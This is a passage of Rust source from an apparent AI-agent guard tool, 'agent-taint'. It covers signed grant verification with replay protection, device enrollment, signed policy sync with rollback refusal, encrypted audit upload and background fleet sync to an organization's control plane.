    grant: &RemoteGrant,
    now_secs: u64,
) -> Result<bool> {
    if grant.machine != machine || !verify_signed_grant(public_key_b64, grant, now_secs)? {
        return Ok(false);
    }
    let nonce = grant.nonce.as_deref().map(str::trim).unwrap_or("");
    if nonce.is_empty() {
        return Ok(false);
    }
    if !matches!(grant.kind.as_str(), "clear_taint" | "allow_once") {
        return Ok(false);
    }
    let exp_unix = grant.exp_unix.unwrap_or(0) as u64;
    if exp_unix <= now_secs {
        return Ok(false);
    }

    let _ug_lock = lock_used_grants(state_dir)?;
    let _sess_lock = lock_session(state_dir, &grant.session_id)
        .ok_or_else(|| anyhow::anyhow!("failed to acquire session lock for `{}`", grant.session_id))?;

    if !session_file_path(state_dir, &grant.session_id).exists() {
        return Ok(false);
    }

    let mut used = load_used_nonces(state_dir, now_secs)?;
    if used.contains_key(nonce) {
        return Ok(false);
    }

    // Persist replay nonce atomically BEFORE mutating session state so a crash or write error
    // cannot leave a clear_taint / allow_once grant replayable.
    used.insert(nonce.to_string(), exp_unix);
    save_used_nonces(state_dir, &used)?;

    match grant.kind.as_str() {
        "clear_taint" => {
            clear_session(state_dir, &grant.session_id)?;
        }
        "allow_once" => {
            let mut state = load_session(state_dir, &grant.session_id);
            state.approved_grants.push(ApprovedGrant {
                tool: grant.tool.clone(),
                rule: grant.rule.clone(),
                target: grant.target.clone(),
                exp_unix,
                nonce: nonce.to_string(),
                consumed_unix: None,
            });
            save_session(state_dir, &state)?;
        }
        _ => unreachable!(),
    }

    Ok(true)
}

/// Verify and record an `allow_once` grant directly into an already-locked `SessionState`
/// (used by `PreToolUse` auto-escalation so we never re-acquire the per-session flock).
pub fn apply_verified_grant_to_locked_session(
    state_dir: &Path,
    state: &mut crate::state::SessionState,
    public_key_b64: &str,
    machine: &str,
    grant: &RemoteGrant,
    now_secs: u64,
) -> Result<bool> {
    if grant.machine != machine
        || grant.session_id != state.session_id
        || grant.kind != "allow_once"
        || !verify_signed_grant(public_key_b64, grant, now_secs)?
    {
        return Ok(false);
    }
    let nonce = grant.nonce.as_deref().map(str::trim).unwrap_or("");
    if nonce.is_empty() {
        return Ok(false);
    }
    let exp_unix = grant.exp_unix.unwrap_or(0) as u64;
    if exp_unix <= now_secs {
        return Ok(false);
    }

    let _ug_lock = lock_used_grants(state_dir)?;
    let mut used = load_used_nonces(state_dir, now_secs)?;
    if used.contains_key(nonce) {
        return Ok(false);
    }
    used.insert(nonce.to_string(), exp_unix);
    save_used_nonces(state_dir, &used)?;

    state.approved_grants.push(ApprovedGrant {
        tool: grant.tool.clone(),
        rule: grant.rule.clone(),
        target: grant.target.clone(),
        exp_unix,
        nonce: nonce.to_string(),
        consumed_unix: None,
    });
    save_session(state_dir, state)?;
    Ok(true)
}

pub struct AutoRequestInput<'a> {
    pub harness: &'a str,
    pub tool: &'a str,
    pub rule: &'a str,
    pub target: &'a str,
    pub session_tainted: bool,
    pub secrets_accessed: bool,
}

/// Submit a `device:v2`-signed `allow_once` approval request from the `PreToolUse` hook and
/// optionally poll briefly (`1..=15`s) for Autopilot or ChatOps approval.
/// Fails soft (`Ok(false)`) when the machine is unenrolled or the control plane is unreachable
/// so local enforcement always remains fail-closed on the original block verdict.
pub fn auto_request_allow_once_in_locked_session(
    policy_path: &Path,
    state_dir: &Path,
    state: &mut crate::state::SessionState,
    input: &AutoRequestInput<'_>,
    wait_secs: u64,
) -> Result<bool> {
    if input.secrets_accessed || state.secrets_accessed {
        return Ok(false);
    }
    let Some(enrollment) = load_enrollment(policy_path)? else {
        return Ok(false);
    };
    validate_machine_id(&enrollment.machine)?;
    let config_dir = config_dir_for_policy(policy_path);
    let backend = KeyBackend::parse(&enrollment.key_backend)?;
    let Ok(signing_key) = load_device_signing_key(backend, &config_dir, &enrollment.machine) else {
        return Ok(false);
    };
    let dev_auth = DeviceAuth {
        machine: &enrollment.machine,
        signing_key: &signing_key,
    };
    let base = enrollment.server.trim_end_matches('/');
    let user = std::env::var("USER").unwrap_or_else(|_| "unknown".into());
    let payload = json!({
        "machine": enrollment.machine,
        "user": user,
        "harness": input.harness,
        "session_id": state.session_id,
        "kind": "allow_once",
        "tool": input.tool,
        "rule": input.rule,
        "target": input.target,
        "session_tainted": input.session_tainted || state.tainted,
        "secrets_accessed": false,
    });

    let raw = curl_request(
        "POST",
        base,
        &format!("{base}/api/v1/requests"),
        None,
        Some(&dev_auth),
        Some(&payload.to_string()),
    )?;
    let mut grant: RemoteGrant =
        serde_json::from_str(&raw).context("parsing /api/v1/requests response")?;
    if grant.status == "approved" {
        return apply_verified_grant_to_locked_session(
            state_dir,
            state,
            &enrollment.server_pubkey_b64,
            &enrollment.machine,
            &grant,
            now_unix(),
        );
    }
    if grant.status != "pending" || wait_secs == 0 {
        return Ok(false);
    }

    let clamped_wait = wait_secs.clamp(1, 15);
    let deadline = std::time::Instant::now() + std::time::Duration::from_secs(clamped_wait);
    let poll_url = format!("{base}/api/v1/requests/{}", grant.id);
    while std::time::Instant::now() < deadline {
        std::thread::sleep(std::time::Duration::from_millis(400));
        let Ok(poll_raw) = curl_request("GET", base, &poll_url, None, Some(&dev_auth), None) else {
            break;
        };
        let Ok(updated) = serde_json::from_str::<RemoteGrant>(&poll_raw) else {
            break;
        };
        grant = updated;
        if grant.status == "approved" {
            return apply_verified_grant_to_locked_session(
                state_dir,
                state,
                &enrollment.server_pubkey_b64,
                &enrollment.machine,
                &grant,
                now_unix(),
            );
        }
        if grant.status != "pending" {
            break;
        }
    }
    Ok(false)
}

pub struct CliApprovalRequest<'a> {
    pub session_id: &'a str,
    pub kind: &'a str,
    pub tool: Option<&'a str>,
    pub rule: Option<&'a str>,
    pub target: Option<&'a str>,
    pub harness: &'a str,
    pub wait_secs: u64,
    pub json_output: bool,
}

pub fn run_request(
    policy_path: &Path,
    state_dir: &Path,
    opts: CliApprovalRequest<'_>,
) -> Result<bool> {
    let enrollment = load_enrollment(policy_path)?.ok_or_else(|| {
        anyhow::anyhow!(
            "machine is not enrolled in taintd cloud (run `agent-taint enroll --server <URL> --join-token <TOKEN>` first)"
        )
    })?;
    validate_machine_id(&enrollment.machine)?;
    let session_id = opts.session_id.trim();
    if session_id.is_empty() {
        bail!("--session-id must not be empty");
    }
    let kind = opts.kind.trim();
    if !matches!(kind, "allow_once" | "clear_taint") {
        bail!("invalid --kind `{kind}` (expected `allow_once` or `clear_taint`)");
    }
    let (tool_str, rule_str) = if kind == "allow_once" {
        let t = opts
            .tool
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .ok_or_else(|| anyhow::anyhow!("--tool is required when --kind is `allow_once`"))?;
        let raw_rule = opts
            .rule
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .ok_or_else(|| anyhow::anyhow!("--rule is required when --kind is `allow_once`"))?;
        let normalized_rule = crate::state::extract_grantable_rule(raw_rule).ok_or_else(|| {
            anyhow::anyhow!(
                "--rule `{raw_rule}` is too generic, too short (< 6 chars), or belongs to a non-overridable security category"
            )
        })?;
        (t.to_string(), normalized_rule)
    } else {
        (
            opts.tool
                .map(str::trim)
                .filter(|s| !s.is_empty())
                .unwrap_or("-")
                .to_string(),
            opts.rule
                .map(str::trim)
                .filter(|s| !s.is_empty())
                .unwrap_or("request clear_taint")
                .to_string(),
        )
    };
    let target_str = opts
        .target
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .unwrap_or("-")
        .to_string();

    // Always derive taint & secret posture truthfully from local session state on disk.
    let local_state = load_session(state_dir, session_id);
    if !session_file_path(state_dir, session_id).exists() {
        let _ = save_session(state_dir, &local_state);
    }

    let config_dir = config_dir_for_policy(policy_path);
    let backend = KeyBackend::parse(&enrollment.key_backend)?;
    let signing_key = load_device_signing_key(backend, &config_dir, &enrollment.machine)?;
    let dev_auth = DeviceAuth {
        machine: &enrollment.machine,
        signing_key: &signing_key,
    };
    let base = enrollment.server.trim_end_matches('/');
    let user = std::env::var("USER").unwrap_or_else(|_| "unknown".into());
    let payload = json!({
        "machine": enrollment.machine,
        "user": user,
        "harness": opts.harness.trim(),
        "session_id": session_id,
        "kind": kind,
        "tool": tool_str,
        "rule": rule_str,
        "target": target_str,
        "session_tainted": local_state.tainted,
        "secrets_accessed": local_state.secrets_accessed,
    });

    let raw = curl_request(
        "POST",
        base,
        &format!("{base}/api/v1/requests"),
        None,
        Some(&dev_auth),
        Some(&payload.to_string()),
    )?;
    let mut grant: RemoteGrant =
        serde_json::from_str(&raw).context("parsing /api/v1/requests response")?;

    if grant.status == "pending" && opts.wait_secs > 0 {
        let clamped_wait = opts.wait_secs.min(300);
        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(clamped_wait);
        let poll_url = format!("{base}/api/v1/requests/{}", grant.id);
        while std::time::Instant::now() < deadline {
            std::thread::sleep(std::time::Duration::from_millis(500));
            let poll_raw = curl_request("GET", base, &poll_url, None, Some(&dev_auth), None)?;
            grant = serde_json::from_str(&poll_raw)
                .context("parsing polled /api/v1/requests/{id} response")?;
            if grant.status != "pending" {
                break;
            }
        }
    }

    let applied = if grant.status == "approved" {
        apply_verified_grant(
            state_dir,
            &enrollment.server_pubkey_b64,
            &enrollment.machine,
            &grant,
            now_unix(),
        )?
    } else {
        false
    };

    if opts.json_output {
        println!(
            "{}",
            serde_json::to_string_pretty(&json!({
                "id": grant.id,
                "machine": grant.machine,
                "session_id": grant.session_id,
                "kind": grant.kind,
                "tool": grant.tool,
                "rule": grant.rule,
                "target": grant.target,
                "status": grant.status,
                "exp_unix": grant.exp_unix,
                "applied": applied,
            }))?
        );
    } else {
        println!(
            "Request #{} [{} {} -> {}]: status={}{}",
            grant.id,
            grant.kind,
            grant.tool,
            grant.target,
            grant.status,
            if applied {
                " (Ed25519 signature verified & applied to local session)"
            } else {
                ""
            }
        );
    }
    Ok(applied)
}

pub fn encrypt_for_recipient(plaintext: &[u8], recipient: &str) -> Result<Vec<u8>> {
    let recipient = recipient.trim();
    if recipient.is_empty() {
        bail!("--encrypt-audit recipient must not be empty");
    }
    if recipient.starts_with('-') {
        bail!("--encrypt-audit recipient must not start with `-`");
    }
    let mut cmd = if recipient.starts_with("age1") {
        let mut c = Command::new("age");
        c.args(["-r", recipient]);
        c
    } else {
        let mut c = Command::new("gpg");
        c.args([
            "--batch",
            "--yes",
            "--no-autostart",
            "--trust-model",
            "always",
            "--encrypt",
            "--recipient",
            recipient,
        ]);
        c
    };
    cmd.stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped());

    let mut child = cmd.spawn().with_context(|| {
        if recipient.starts_with("age1") {
            "failed to execute `age` (install `age` for age1... E2EE audit encryption)"
        } else {
            "failed to execute `gpg` for E2EE audit encryption"
        }
    })?;
    if let Some(mut stdin) = child.stdin.take() {
        stdin.write_all(plaintext)?;
    }
    let out = child.wait_with_output()?;
    if !out.status.success() {
        bail!(
            "E2EE audit encryption failed ({}): {}",
            out.status,
            String::from_utf8_lossy(&out.stderr).trim()
        );
    }
    Ok(out.stdout)
}

/// Build a privacy-preserving audit event payload for fleet ingestion.
///
/// Privacy directive: never ship free-text tool arguments (`detail`, commands, queries,
/// file paths, or prompts) to a remote control plane. Only structured metadata
/// (`action`, `tool`, `rule`, and `target_host`/`mcp_server`) leaves the endpoint.
fn clean_sync_rule(raw: &str) -> String {
    let mut s = raw.trim();
    if let Some(rest) = s.strip_prefix("agent-taint: BLOCKED ") {
        s = rest;
    } else if let Some(rest) = s.strip_prefix("agent-taint: ") {
        s = rest;
    }
    if let Some(idx) = s.find(" (session `") {
        s = &s[..idx];
    }
    let s = s.trim();
    if let Some(inner) = s.strip_prefix('(').and_then(|x| x.strip_suffix(')')) {
        inner.trim().to_string()
    } else {
        s.to_string()
    }
}

fn sanitize_sync_skill(raw: Option<&str>) -> Option<String> {
    let s = raw?;
    let cleaned: String = s
        .trim()
        .chars()
        .filter(|c| !c.is_control())
        .take(128)
        .collect();
    let trimmed = cleaned.trim();
    if trimmed.is_empty() || trimmed == "-" {
        None
    } else {
        Some(trimmed.to_string())
    }
}

fn build_audit_sync_event(machine: &str, user: &str, v: &Value) -> Value {
    let action = v
        .get("action")
        .or_else(|| v.get("verdict"))
        .or_else(|| v.get("event"))
        .and_then(|x| x.as_str())
        .unwrap_or("AUDIT");
    let target = v
        .get("target_host")
        .or_else(|| v.get("mcp_server"))
        .or_else(|| v.get("host"))
        .and_then(|x| x.as_str())
        .unwrap_or("-");
    let rule = v
        .get("reason")
        .and_then(|x| x.as_str())
        .map(clean_sync_rule)
        .filter(|s| !s.is_empty())
        .unwrap_or_else(|| "-".to_string());
    let skill = sanitize_sync_skill(v.get("skill").and_then(|x| x.as_str()));
    json!({
        "machine": machine,
        "user": user,
        "harness": v.get("harness").and_then(|x| x.as_str()).unwrap_or("unknown"),
        "session_id": v.get("session_id").and_then(|x| x.as_str()).unwrap_or("-"),
        "action": action,
        "tool": v.get("tool").and_then(|x| x.as_str()).unwrap_or("-"),
        "rule": rule,
        "target": target,
        "skill": skill,
    })
}

fn hostname_str() -> String {
    std::env::var("HOSTNAME")
        .ok()
        .filter(|s| !s.is_empty())
        .or_else(|| {
            fs::read_to_string("/etc/hostname")
                .ok()
                .map(|s| s.trim().to_string())
                .filter(|s| !s.is_empty())
        })
        .unwrap_or_else(|| "unknown-host".into())
}

fn audit_offset_path(state_dir: &Path) -> PathBuf {
    state_dir
        .parent()
        .map(|p| p.join("audit_sync.offset"))
        .unwrap_or_else(|| state_dir.join("audit_sync.offset"))
}

fn load_audit_offset(state_dir: &Path) -> u64 {
    fs::read_to_string(audit_offset_path(state_dir))
        .ok()
        .and_then(|s| s.trim().parse::<u64>().ok())
        .unwrap_or(0)
}

fn save_audit_offset(state_dir: &Path, offset: u64) -> Result<()> {
    let path = audit_offset_path(state_dir);
    write_private_atomic(&path, format!("{offset}\n").as_bytes())
}

pub fn read_new_audit_lines(audit_path: &Path, prev_offset: u64) -> Result<(Vec<String>, u64)> {
    if !audit_path.exists() {
        return Ok((Vec::new(), 0));
    }
    let mut f = fs::File::open(audit_path)?;
    let len = f.metadata()?.len();
    let start = if len < prev_offset { 0 } else { prev_offset };
    if len <= start {
        return Ok((Vec::new(), start));
    }
    f.seek(SeekFrom::Start(start))?;
    let mut buf = Vec::with_capacity((len - start) as usize);
    f.read_to_end(&mut buf)?;

    // Only consume up to the last newline so we never split a line currently being written.
    let Some(last_nl) = buf.iter().rposition(|&b| b == b'\n') else {
        return Ok((Vec::new(), start));
    };
    let consumed = (last_nl + 1) as u64;
    let chunk = String::from_utf8_lossy(&buf[..=last_nl]);
    let lines = chunk
        .lines()
        .map(str::trim)
        .filter(|l| !l.is_empty())
        .map(String::from)
        .collect();
    Ok((lines, start + consumed))
}

#[derive(Debug, serde::Serialize, Deserialize)]
struct PolicyMeta {
    profile: String,
    version: i64,
}

fn policy_meta_path(policy_path: &Path) -> PathBuf {
    let name = policy_path
        .file_name()
        .and_then(|s| s.to_str())
        .unwrap_or("policy.json");
    policy_path.with_file_name(format!("{name}.version"))
}

fn policy_sig_path(policy_path: &Path) -> PathBuf {
    let name = policy_path
        .file_name()
        .and_then(|s| s.to_str())
        .unwrap_or("policy.json");
    policy_path.with_file_name(format!("{name}.sig"))
}

#[cfg(test)]
fn load_policy_meta(path: &Path) -> Option<PolicyMeta> {
    serde_json::from_slice(&fs::read(path).ok()?).ok()
}

fn load_policy_meta_strict(path: &Path) -> Result<Option<PolicyMeta>> {
    let bytes = match fs::read(path) {
        Ok(b) => b,
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => return Ok(None),
        Err(e) => {
            return Err(e).with_context(|| format!("reading policy version file {}", path.display()));
        }
    };
    let meta: PolicyMeta = serde_json::from_slice(&bytes).with_context(|| {
        format!(
            "corrupt policy version file {} (refusing potential rollback)",
            path.display()
        )
    })?;
    Ok(Some(meta))
}

fn save_policy_meta(path: &Path, meta: &PolicyMeta) -> Result<()> {
    write_private_atomic(path, &serde_json::to_vec(meta)?)
        .with_context(|| format!("writing {}", path.display()))
}

#[derive(Debug, Deserialize)]
struct EnrollResponse {
    machine: String,
    kind: String,
    profile: String,
    server_pubkey_b64: String,
}

pub fn run_enroll(
    server: &str,
    join_token: &str,
    kind: Option<&str>,
    machine_override: Option<&str>,
    policy_path: &Path,
    allow_file_key: bool,
) -> Result<()> {
    let backend = detect_key_backend(allow_file_key)?;
    if backend == KeyBackend::File {
        eprintln!(
            "Warning: using 0600 file key backend (--allow-file-key). Prefer systemd-creds or macOS Keychain where available."
        );
    }

    let base = server.trim_end_matches('/');
    let machine = machine_override
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .map(String::from)
        .unwrap_or_else(hostname_str);
    validate_machine_id(&machine)?;
    let user = std::env::var("USER").unwrap_or_else(|_| "unknown".into());

    let seed = generate_ed25519_seed()?;
    let sk = SigningKey::from_bytes(&seed);
    let pubkey_b64 = B64.encode(sk.verifying_key().to_bytes());

    let payload = json!({
        "join_token": join_token.trim(),
        "machine": machine,
        "user": user,
        "os": std::env::consts::OS,
        "kind": kind,
        "device_pubkey_b64": pubkey_b64,
    });
    let raw = curl_request(
        "POST",
        base,
        &format!("{base}/api/v1/enroll"),
        None,
        None,
        Some(&payload.to_string()),
    )?;
    let resp: EnrollResponse =
        serde_json::from_str(&raw).context("parsing enrollment response")?;
    validate_machine_id(&resp.machine)?;
    if resp.machine != machine {
        bail!(
            "REFUSED: enrollment server returned mismatched machine `{}` (expected `{machine}`)",
            resp.machine
        );
    }

    let config_dir = config_dir_for_policy(policy_path);
    store_device_seed(backend, &config_dir, &machine, &seed)?;

    let cfg = CloudEnrollment {
        server: base.to_string(),
        server_pubkey_b64: resp.server_pubkey_b64,
        machine: machine.clone(),
        kind: resp.kind.clone(),
        key_backend: backend.as_str().to_string(),
    };
    save_enrollment(policy_path, &cfg)?;

    println!(
        "Enrolled '{}' (kind={}, profile={}) with {}",
        machine, resp.kind, resp.profile, base
    );
    println!("  Device key backend : {}", backend.as_str());
    println!(
        "  Enrollment config  : {}",
        cloud_config_path(policy_path).display()
    );
    println!("  Next: run `agent-taint sync --push-discover --push-audit --apply-grants` (no token needed!).");
    if backend == KeyBackend::SystemdCreds {
        println!(
            "  systemd unit tip   : add `LoadCredentialEncrypted=device_key:{}` to your agent-taint-sync.service",
            device_cred_path(&config_dir).display()
        );
    }
    Ok(())
}

/// Spawn a detached, silent background `agent-taint sync --push-audit --apply-grants` when this
/// machine is cloud-enrolled (`cloud.json` present) and the rate-limit stamp has aged past
/// `min_interval_secs` (5s on block/ask events so the Cloud Audit Feed updates immediately; 45s on
/// normal hook calls so published Cloud policy changes apply automatically without manual `sync`).
pub fn maybe_spawn_background_cloud_sync(
    policy_path: &Path,
    state_dir: &Path,
    urgent_audit_flush: bool,
) {
    if std::env::var_os("AGENT_TAINT_NO_BG_SYNC").is_some() {
        return;
    }
    if !cloud_config_path(policy_path).exists() {
        return;
    }
    let Ok(exe) = std::env::current_exe() else {
        return;
    };
    let exe_name = exe.file_name().and_then(|s| s.to_str()).unwrap_or("");
    if exe_name != "agent-taint" && exe_name != "agent-taint.exe" {
        return;
    }

    let min_interval_secs: u64 = if urgent_audit_flush { 5 } else { 45 };
    let stamp_path = state_dir.join(".auto-sync.stamp");
    if let Ok(meta) = fs::metadata(&stamp_path)
        && let Ok(modified) = meta.modified()
        && let Ok(elapsed) = modified.elapsed()
        && elapsed.as_secs() < min_interval_secs
    {
        return;
    }

    let _ = fs::create_dir_all(state_dir);
    if fs::OpenOptions::new()
        .create(true)
        .write(true)
        .truncate(true)
        .mode(0o600)
        .open(&stamp_path)
        .and_then(|mut f| f.write_all(b"1"))
        .is_err()
    {
        return;
    }

    let sync_target = if policy_path
        .file_name()
        .and_then(|s| s.to_str())
        .is_some_and(|n| n == "fleet-policy.json")
    {
        policy_path.to_path_buf()
    } else {
        crate::policy::fleet_policy_path_for(policy_path)
    };
    let mut cmd = Command::new(exe);
    cmd.arg("--policy")
        .arg(&sync_target)
        .arg("--state-dir")
        .arg(state_dir)
        .arg("sync")
        .arg("--push-audit")
        .arg("--apply-grants")
        .env("AGENT_TAINT_NO_BG_SYNC", "1")
        .stdin(Stdio::null())
        .stdout(Stdio::null())
        .stderr(Stdio::null());
    #[cfg(unix)]
    {
        use std::os::unix::process::CommandExt;
        cmd.process_group(0);
    }
    let _ = cmd.spawn();
}

#[allow(clippy::too_many_arguments)]
pub fn run_sync(
    server: Option<&str>,
    pubkey_b64: Option<&str>,
    token: Option<&str>,
    profile: Option<&str>,
    kind: Option<&str>,
    machine_override: Option<&str>,
    policy_path: &Path,
    state_dir: &Path,
    push_discover: bool,
    push_audit: bool,
    encrypt_audit_recipient: Option<&str>,
    apply_grants: bool,
    sync_mcp_pins: bool,
    dry_run: bool,
) -> Result<()> {
    let enrollment = load_enrollment(policy_path)?;
    let (resolved_server, resolved_pubkey, resolved_machine, resolved_kind, device_sk) =
        if let (Some(srv), Some(pk)) = (server, pubkey_b64) {
            let m = machine_override
                .map(str::trim)
                .filter(|s| !s.is_empty())
                .map(String::from)
                .unwrap_or_else(hostname_str);
            (srv.to_string(), pk.to_string(), m, kind.map(String::from), None)
        } else if let Some(enr) = enrollment {
            validate_machine_id(&enr.machine)?;
            let backend = KeyBackend::parse(&enr.key_backend)?;
            let config_dir = config_dir_for_policy(policy_path);
            let sk = load_device_signing_key(backend, &config_dir, &enr.machine)?;
            let srv = server.map(String::from).unwrap_or(enr.server);
            let pk = pubkey_b64.map(String::from).unwrap_or(enr.server_pubkey_b64);
            let k = kind.map(String::from).or(Some(enr.kind));
            (srv, pk, enr.machine, k, Some(sk))
        } else {
            bail!(
                "Not enrolled and --server / --pubkey not provided.\n\
                 Enroll once with `agent-taint enroll --server <URL> --join-token <TOKEN>` \
                 or pass `--server` and `--pubkey`."
            );
        };

    let dev_auth = device_sk.as_ref().map(|sk| DeviceAuth {
        machine: &resolved_machine,
        signing_key: sk,
    });

    let base = resolved_server.trim_end_matches('/');
    let machine = resolved_machine.as_str();
    let pubkey_b64 = resolved_pubkey.as_str();
    let user = std::env::var("USER").unwrap_or_else(|_| "unknown".into());

    let requested_profile = profile.map(str::trim).filter(|s| !s.is_empty());
    let mut policy_url = if let Some(prof) = requested_profile {
        format!("{base}/api/v1/policy?profile={}", query_escape(prof))
    } else {
        format!("{base}/api/v1/policy?machine={}", query_escape(machine))
    };
    if dry_run {
        policy_url.push_str("&dry_run=1");
    }
    let raw = curl_request(
        "GET",
        base,
        &policy_url,
        token,
        dev_auth.as_ref(),
        None,
    )?;
    let env: SignedPolicyEnvelope =
        serde_json::from_str(&raw).context("parsing signed policy response")?;
    let canonical = serde_json::to_string(&env.policy)?;

    if !verify_signed_policy(
        pubkey_b64,
        &env.profile,
        env.version,
        &env.updated_at,
        &canonical,
        &env.signature_b64,
    )? {
        bail!(
            "REFUSED: Ed25519 signature verification failed for policy {} v{} from {base}",
            env.profile,
            env.version
        );
    }

    // A bearer-token endpoint names the profile it wants and must get that one. (An enrolled device gets the
    // profile the server assigned to it, whatever it asks for.)
    if dev_auth.is_none()
        && let Some(want) = requested_profile
        && want != env.profile
    {
        bail!(
            "REFUSED: asked {base} for policy profile `{want}` but received `{}`",
            env.profile
        );
    }
    // Global monotonic version anti-rollback across all profiles: an older signed policy (even from
    // a different profile) must never replace a newer policy version already applied.
    let meta_path = policy_meta_path(policy_path);
    if let Some(prev) = load_policy_meta_strict(&meta_path)?
        && env.version < prev.version
    {
        bail!(
            "REFUSED: policy {} v{} from {base} is older than {} v{} already applied (rollback)",
            env.profile,
            env.version,
            prev.profile,
            prev.version
        );
    }

    let verified_policy: Policy =
        serde_json::from_value(env.policy.clone()).context("parsing verified policy JSON")?;

    if dry_run {
        println!(
            "Verified signed policy [{}] v{} ({}) — dry-run, not writing {}",
            env.profile,
            env.version,
            env.updated_at,
            policy_path.display()
        );
    } else {
        save_policy(policy_path, &verified_policy)?;
        let sig_path = policy_sig_path(policy_path);
        write_private_atomic(&sig_path, &serde_json::to_vec_pretty(&env)?)
            .with_context(|| format!("writing {}", sig_path.display()))?;
        save_policy_meta(
            &meta_path,
            &PolicyMeta {
                profile: env.profile.clone(),
                version: env.version,
            },
        )?;
        println!(
            "Verified and applied signed policy [{}] v{} ({}) -> {}",
            env.profile,
            env.version,
            env.updated_at,
            policy_path.display()
        );
    }

    if push_discover {
        let report = discover_local()?;
        let mut mcp_servers = Vec::new();
        for m in &report.local_mcps {
            mcp_servers.push(json!({"name": m, "transport": "stdio"}));
        }
        for m in &report.remote_mcps {
            mcp_servers.push(json!({"name": m, "transport": "remote"}));
        }
        let skill_count = report.skills.len();
        let payload = json!({
            "machine": machine,
            "user": user,
            "kind": resolved_kind,
            "os": std::env::consts::OS,
            "agent_taint_version": env!("CARGO_PKG_VERSION"),
            "policy_version": env.version,
            "harnesses": report.installed_harnesses,
            "unhooked_harnesses": report.unhooked_harnesses,
            "mcp_servers": mcp_servers,
            "ssh_hosts": report.ssh_hosts,
            "skills": report.skills,
        });
        if dry_run {
            println!(
                "Dry-run: would POST discover snapshot ({} MCPs, {} skill/config file(s))",
                mcp_servers.len(),
                skill_count
            );
        } else {
            curl_request(
                "POST",
                base,
                &format!("{base}/api/v1/ingest/discover"),
                token,
                dev_auth.as_ref(),
                Some(&payload.to_string()),
            )?;
            println!(
                "Shipped discover snapshot ({} MCPs, {} skill/config file(s)) to {base}",
                mcp_servers.len(),
                skill_count
            );
        }
    }

    // 3. Optionally push audit.jsonl events (E2EE encrypted blob when --encrypt-audit is set).
    // Events tagged `fleet_managed: false` come from unmanaged personal folders and never leave the machine.
    if let Some(recipient) = encrypt_audit_recipient {
        let audit_path = audit_log_path(state_dir);
        if audit_path.exists() {
            let raw_text = fs::read_to_string(&audit_path).unwrap_or_default();
            let filtered_lines: Vec<&str> = raw_text
                .lines()
                .filter(|line| {
                    serde_json::from_str::<Value>(line)
                        .ok()
                        .and_then(|v| v.get("fleet_managed").and_then(|b| b.as_bool()))
                        != Some(false)
                })
                .collect();
            let content = if filtered_lines.is_empty() {
                Vec::new()
            } else {
                format!("{}\n", filtered_lines.join("\n")).into_bytes()
            };
            let event_count = filtered_lines.len();
            if !content.is_empty() {
                if dry_run {
                    println!(
                        "Dry-run: would E2EE-encrypt {} audit event(s) for {} and POST to /api/v1/ingest/encrypted-audit",
                        event_count, recipient
                    );
                } else {
                    let ciphertext = encrypt_for_recipient(&content, recipient)?;
                    let payload = json!({
                        "machine": machine,
                        "user": user,
                        "event_count": event_count,
                        "ciphertext_b64": B64.encode(&ciphertext),
                    });
                    curl_request(
                        "POST",
                        base,
                        &format!("{base}/api/v1/ingest/encrypted-audit"),
                        token,
                        dev_auth.as_ref(),
                        Some(&payload.to_string()),
                    )?;
                    println!(
                        "Shipped E2EE encrypted audit blob ({} event(s), {} bytes ciphertext) to {base}",
                        event_count,
                        ciphertext.len()
                    );
                }
            }
        }
    } else if push_audit {
        let audit_path = audit_log_path(state_dir);
        let prev_offset = load_audit_offset(state_dir);
        let (new_lines, next_offset) = read_new_audit_lines(&audit_path, prev_offset)?;
        let mut events = Vec::new();
        for line in &new_lines {
            if let Ok(v) = serde_json::from_str::<Value>(line) {
                if v.get("fleet_managed").and_then(|b| b.as_bool()) == Some(false) {
                    continue;
                }
                events.push(build_audit_sync_event(machine, &user, &v));
            }
        }
        if !events.is_empty() {
            let payload = json!({ "events": events });
            if dry_run {
                println!("Dry-run: would POST {} new audit event(s)", events.len());
            } else {
                curl_request(
                    "POST",
                    base,
                    &format!("{base}/api/v1/ingest/audit"),
                    token,
                    dev_auth.as_ref(),
                    Some(&payload.to_string()),
                )?;
                save_audit_offset(state_dir, next_offset)?;
                println!("Shipped {} new audit event(s) to {base}", events.len());
            }
        } else if next_offset != prev_offset && !dry_run {
            save_audit_offset(state_dir, next_offset)?;
        }
    }

    if apply_grants {
        let raw_reqs = curl_request(
            "GET",
            base,
            &format!("{base}/api/v1/requests?status=approved&limit=50"),
            token,
            dev_auth.as_ref(),
            None,
        )?;
        let grants: Vec<RemoteGrant> =
            serde_json::from_str(&raw_reqs).context("parsing approved grants response")?;
        let now = now_unix();
        let mut applied = 0usize;
        for g in &grants {
            if dry_run {
                if g.machine == machine
                    && verify_signed_grant(pubkey_b64, g, now)?
                    && session_file_path(state_dir, &g.session_id).exists()
                {
                    println!(
                        "Dry-run: would apply verified {} grant #{} for session {}",
                        g.kind, g.id, g.session_id
                    );
                    applied += 1;
                }
            } else if apply_verified_grant(state_dir, pubkey_b64, machine, g, now)? {
                println!(
                    "Applied verified {} grant #{} for session {}",
                    g.kind, g.id, g.session_id
                );
                applied += 1;
            }
        }
        if applied == 0 {
            println!("No new remote grants to apply.");
        }
    }

    if sync_mcp_pins {
        let raw_pins = curl_request(
            "GET",
            base,
            &format!("{base}/api/v1/mcp-pins"),
            token,
            dev_auth.as_ref(),
            None,
        )?;
        let resp: SignedMcpPinsResponse =
            serde_json::from_str(&raw_pins).context("parsing signed /api/v1/mcp-pins response")?;
        let pins = apply_verified_org_mcp_pins(state_dir, pubkey_b64, &resp, dry_run)?;
        let org_pin_path = crate::mcp_proxy::default_org_pin_file(state_dir);
        if dry_run {
            println!(
                "Verified signed org MCP pin catalog v{} ({} pin(s), updated {}) — dry-run, not writing {}",
                resp.version,
                pins.len(),
                resp.updated_at,
                org_pin_path.display()
            );
        } else {
            println!(
                "Verified and saved org MCP pin catalog v{} ({} pin(s)) -> {}",
                resp.version,
                pins.len(),
                org_pin_path.display()
            );
        }
    }

    let gate_dir = default_agent_gate_dir()?;
    let gate_meta_exists = org_gate_pins_meta_path(&gate_dir).exists();
    match curl_request(
        "GET",
        base,
        &format!("{base}/api/v1/gate-pins"),
        token,
        dev_auth.as_ref(),
        None,
    ) {
